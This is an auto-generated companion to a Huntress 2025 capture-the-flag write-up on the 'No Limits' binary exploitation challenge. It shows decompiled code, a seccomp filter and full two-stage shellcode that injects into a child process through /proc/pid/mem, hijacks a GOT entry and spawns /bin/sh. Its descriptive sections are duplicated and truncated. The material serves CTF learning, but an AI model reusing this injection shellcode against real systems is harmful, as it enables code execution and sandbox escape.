# 02 No Limits

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-BC50F0E53ACFB24A`
> Repository: r34w0k3n/huntress2025
> Original path: Challenges/Day 30/02 - No Limits.md
> Source: https://github.com/r34w0k3n/huntress2025/blob/e8395f3ac8eff608ab82671ec61d68ab1e0e9867/Challenges/Day%2030/02%20-%20No%20Limits.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: reverse_engineering

**Category:** `reverse_engineering`
**Subcategory:** `binary_patching`
**Platform:** Huntress 2025
**Difficulty:** 

## Description

Category: Binary Exploitation Author: Wittner The no_limits file was an x64 ELF executable hosted on the challenge instance. It displayed this menu when connected to: This resulted in a disconnect as the program attempted to call an invalid adress. To begin the reverse engineering process, the first thing I did was run checksec: Stack canaries and NX, but no PIE. Partial RELRO meant it would be possible to overwrite GOT entries. Looking at the main function, it was clear that the program immediately forked: The child process would then allocate some memory and enter an infinite loop. Obtaining the PID of that child was possible through the menu. The other two menu options did exactly as they suggested; option 1 allocated memory and wrote our data to it, while option 3 would attempt to call a user supplied address. The CreateMemory function did nothing special at all: Things got interesti

## Concept

Category: Binary Exploitation Author: Wittner The no_limits file was an x64 ELF executable hosted on the challenge instance. It displayed this menu when connected to: This resulted in a disconnect as the program attempted to call an invalid adress. To begin the reverse engineering process, the first thing I did was run checksec: Stack canaries and NX, but no PIE. Partial RELRO meant it would be possible to overwrite GOT entries. Looking at the main function, it was clear that the program immediately forked: The child process would then allocate some memory and enter an infinite loop. Obtaining the PID of that child was possible through the menu. The other two menu options did exactly as they suggested; option 1 allocated memory and wrote our data to it, while option 3 would attempt to call a user supplied address. The CreateMemory function did nothing special at all: Things got interesti

## Objective

Reproduce the documented solution for 02 No Limits and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Documented command 1
- Documented command 2
- Documented command 3
- Documented command 4

## Tools

netcat, python, pwntools, checksec, file

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

```bash
nc {target_ip} 9999
Enter the command you want to do:
1) Create Memory
2) Get Debug Informationn
3) Execute Code
4) Exit
1
How big do you want your memory to be?
100
What permissions would you like for the memory?
7
What do you want to include?
test
Wrote your buffer at 0x7bdca9c5c000
Enter the command you want to do:
5) Create Memory
6) Get Debug Informationn
7) Execute Code
8) Exit
2
Debug information:
Child PID = 12
Enter the command you want to do:
9) Create Memory
10) Get Debug Informationn
11) Execute Code
12) Exit
3
Where do you want to execute code?
100
```

### exploitation: Documented command 2

Run the documented command 2 and inspect its output.

```c
int __fastcall main(int argc, const char **argv, const char **envp)
{
  unsigned int v4; // [rsp+0h] [rbp-70h] BYREF
  int v5; // [rsp+4h] [rbp-6Ch] BYREF
  unsigned int v6; // [rsp+8h] [rbp-68h]
  int v7; // [rsp+Ch] [rbp-64h]
  int n[2]; // [rsp+10h] [rbp-60h] BYREF
  void (*v9)(void); // [rsp+18h] [rbp-58h] BYREF
  void *ptr; // [rsp+20h] [rbp-50h]
  void *v11; // [rsp+28h] [rbp-48h]
  void (*v12)(void); // [rsp+30h] [rbp-40h]
  char *Memory; // [rsp+38h] [rbp-38h]
  char s[11]; // [rsp+44h] [rbp-2Ch] BYREF
  char v15[11]; // [rsp+4Fh] [rbp-21h] BYREF
  char s1[14]; // [rsp+5Ah] [rbp-16h] BYREF
  unsigned __int64 v17; // [rsp+68h] [rbp-8h]

  v17 = __readfsqword(0x28u);
  ptr = 0LL;
  v4 = 0;
  v11 = 0LL;
  v5 = 0;
  v7 = 0;
  *n = 0LL;
  v9 = 0LL;
  v12 = 0LL;
  Setup(argc, argv, envp);
  v6 = fork();
  if ( v6 )
  {
    while ( 1 )
    {
      puts("Enter the command you want to do:");
      menu();
      memset(s, 0, sizeof(s));
      v5 = 0;
      fgets(s, 11, stdin);
      __isoc99_sscanf(s, "%d", &v5);
      if ( v5 == 4 )
        break;
      if ( v5 <= 4 )
      {
        switch ( v5 )
        {
          case 3:
            puts("Where do you want to execute code?");
            __isoc99_scanf("%lx", &v9);
            ProtectProgram();
            v12 = v9;
            v9();
            goto LABEL_16;
          case 1:
            puts("How big do you want your memory to be?");
            fgets(v15, 11, stdin);
            __isoc99_sscanf(v15, "%lu", n);
            puts("What permissions would you like for the memory?");
            fgets(s1, 11, stdin);
            __isoc99_sscanf(s1, "%d", &v4);
            fflush(stdin);
            Memory = CreateMemory(*n, v4);
            puts("What do you want to include?");
            fgets(Memory, n[0], stdin);
            printf("Wrote your buffer at %p\n", Memory);
            free(ptr);
            ptr = 0LL;
            break;
          case 2:
            puts("Debug information:");
            printf("Child PID = %d\n", v6);
            break;
        }
      }
    }
  }
  else
  {
    ptr = malloc(0x100uLL);
    while ( 1 )
    {
      strcpy(s1, "Hello world!\n");
      if ( !strncmp(s1, "Give me the flag!", 0x11uLL) )
        printf("I will not give you the flag!");
      v7 = strncmp(s1, "exit", 4uLL);
      if ( !v7 )
        break;
      sleep(5u);
    }
  }
LABEL_16:
  if ( ptr )
    free(ptr);
  free(v11);
  return 0;
}
```

### exploitation: Documented command 3

Run the documented command 3 and inspect its output.

```c
void *__fastcall CreateMemory(__int64 a1, int a2)
{
  void *v3; // [rsp+18h] [rbp-8h]

  v3 = mmap(0LL, (a1 + 4095) & 0xFFFFFFFFFFFFF000LL, a2 | 1u, 34, -1, 0LL);
  if ( v3 == -1LL )
    perror("mmap");
  return v3;
}
```

### exploitation: Documented command 4

Run the documented command 4 and inspect its output.

```c
__int64 ProtectProgram()
{
  int v1; // [rsp+4h] [rbp-Ch]
  int v2; // [rsp+4h] [rbp-Ch]
  int v3; // [rsp+4h] [rbp-Ch]
  int v4; // [rsp+4h] [rbp-Ch]
  int v5; // [rsp+4h] [rbp-Ch]
  int v6; // [rsp+4h] [rbp-Ch]
  int v7; // [rsp+4h] [rbp-Ch]
  int v8; // [rsp+4h] [rbp-Ch]
  int v9; // [rsp+4h] [rbp-Ch]
  int v10; // [rsp+4h] [rbp-Ch]
  int v11; // [rsp+4h] [rbp-Ch]
  int v12; // [rsp+4h] [rbp-Ch]
  int v13; // [rsp+4h] [rbp-Ch]
  int v14; // [rsp+4h] [rbp-Ch]
  int v15; // [rsp+4h] [rbp-Ch]
  int v16; // [rsp+4h] [rbp-Ch]
  int v17; // [rsp+4h] [rbp-Ch]
  int v18; // [rsp+4h] [rbp-Ch]
  int v19; // [rsp+4h] [rbp-Ch]
  int v20; // [rsp+4h] [rbp-Ch]
  int v21; // [rsp+4h] [rbp-Ch]
  __int64 v22; // [rsp+8h] [rbp-8h]

  v22 = seccomp_init(0LL);
  v1 = seccomp_rule_add(v22, 2147418112LL, 4LL, 0LL);
  v2 = seccomp_rule_add(v22, 2147418112LL, 5LL, 0LL) | v1;
  v3 = seccomp_rule_add(v22, 2147418112LL, 6LL, 0LL) | v2;
  v4 = seccomp_rule_add(v22, 2147418112LL, 8LL, 0LL) | v3;
  v5 = seccomp_rule_add(v22, 2147418112LL, 10LL, 0LL) | v4;
  v6 = seccomp_rule_add(v22, 2147418112LL, 12LL, 0LL) | v5;
  v7 = seccomp_rule_add(v22, 2147418112LL, 21LL, 0LL) | v6;
  v8 = seccomp_rule_add(v22, 2147418112LL, 24LL, 0LL) | v7;
  v9 = seccomp_rule_add(v22, 2147418112LL, 32LL, 0LL) | v8;
  v10 = seccomp_rule_add(v22, 2147418112LL, 33LL, 0LL) | v9;
  v11 = seccomp_rule_add(v22, 2147418112LL, 56LL, 0LL) | v10;
  v12 = seccomp_rule_add(v22, 2147418112LL, 57LL, 0LL) | v11;
  v13 = seccomp_rule_add(v22, 2147418112LL, 58LL, 0LL) | v12;
  v14 = seccomp_rule_add(v22, 2147418112LL, 60LL, 0LL) | v13;
  v15 = seccomp_rule_add(v22, 2147418112LL, 62LL, 0LL) | v14;
  v16 = seccomp_rule_add(v22, 2147418112LL, 1LL, 0LL) | v15;
  v17 = seccomp_rule_add(v22, 2147418112LL, 2LL, 0LL) | v16;
  v18 = seccomp_rule_add(v22, 2147418112LL, 96LL, 0LL) | v17;
  v19 = seccomp_rule_add(v22, 2147418112LL, 102LL, 0LL) | v18;
  v20 = seccomp_rule_add(v22, 2147418112LL, 104LL, 0LL) | v19;
  v21 = seccomp_rule_add(v22, 2147418112LL, 231LL, 0LL) | v20;
  if ( seccomp_load(v22) | v21 )
  {
    perror("seccomp");
    exit(1);
  }
  return seccomp_release(v22);
}
```

### exploitation: Documented command 5

Run the documented command 5 and inspect its output.

```bash
cat /usr/include/linux/seccomp.h | grep SECCOMP_RET_ALLOW
#define SECCOMP_RET_ALLOW	 0x7fff0000U /* allow */
```

### exploitation: Documented command 6

Run the documented command 6 and inspect its output.

```c
.intel_syntax noprefix
.globl _start

/* ========== stage1 (executes in parent) ========== */
_start:	
	/* align stack */
	add rsp, 8

	/* open("/proc//mem", O_WRONLY) */
	lea rdi, proc_mem[rip]
	mov rsi, 1
	xor rdx, rdx
	mov rax, 2
	syscall

	/* save file descriptor */
	mov rdi, rax

	/* lseek() to .text address */
	mov rax, 8
	mov rsi, 0x4012B0
	xor rdx, rdx
	syscall

	/* calculate stage2 address and size */
	lea rsi, stage2_head[rip]
	lea rdx, stage2_tail[rip]
	sub rdx, rsi

	/* write() stage2 bytes to .text */
	mov rax, 1
	syscall

	/* lseek() to sleep() .got.plt entry */
	mov rax, 8
	mov rsi, 0x4040A8
	xor rdx, rdx
	syscall
	
	/* write() .text address to sleep() .got.plt entry */
	mov rax, 1
	lea rsi, text_addr[rip]
	mov rdx, 8
	syscall

loop:
	/* infinite loop to keep parent alive */
	jmp loop

/* ========== stage2 (executes in child) ========== */
stage2_head:
	/* dup2(1, 0) redirect socket->stdin file descriptor */
	mov rax, 33
	mov rdi, 1
	xor rsi, rsi
	syscall
	
	/* execve("/bin/sh", ["/bin/sh", null], null) */
	xor rdi, rdi
	push rdi
	mov rdi, 0x68732F6E69622F2F
	push rdi
	mov rdi, rsp
	xor rsi, rsi
	push rsi
	push rdi
	mov rsi, rsp
	xor rdx, rdx
	mov rax, 59
	syscall

	/* exit() */
	mov rax, 60
	xor rdi, rdi
	syscall    

proc_mem:
	.asciz "/proc/%i/mem"
	
text_addr:
	.quad 0x4012B0

stage2_tail:
```

## Source

- Repository: `r34w0k3n/huntress2025`
- Path: `Challenges/Day 30/02 - No Limits.md`
- Commit: `e8395f3ac8eff608ab82671ec61d68ab1e0e9867`
- URL: https://github.com/r34w0k3n/huntress2025/blob/e8395f3ac8eff608ab82671ec61d68ab1e0e9867/Challenges/Day%2030/02%20-%20No%20Limits.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
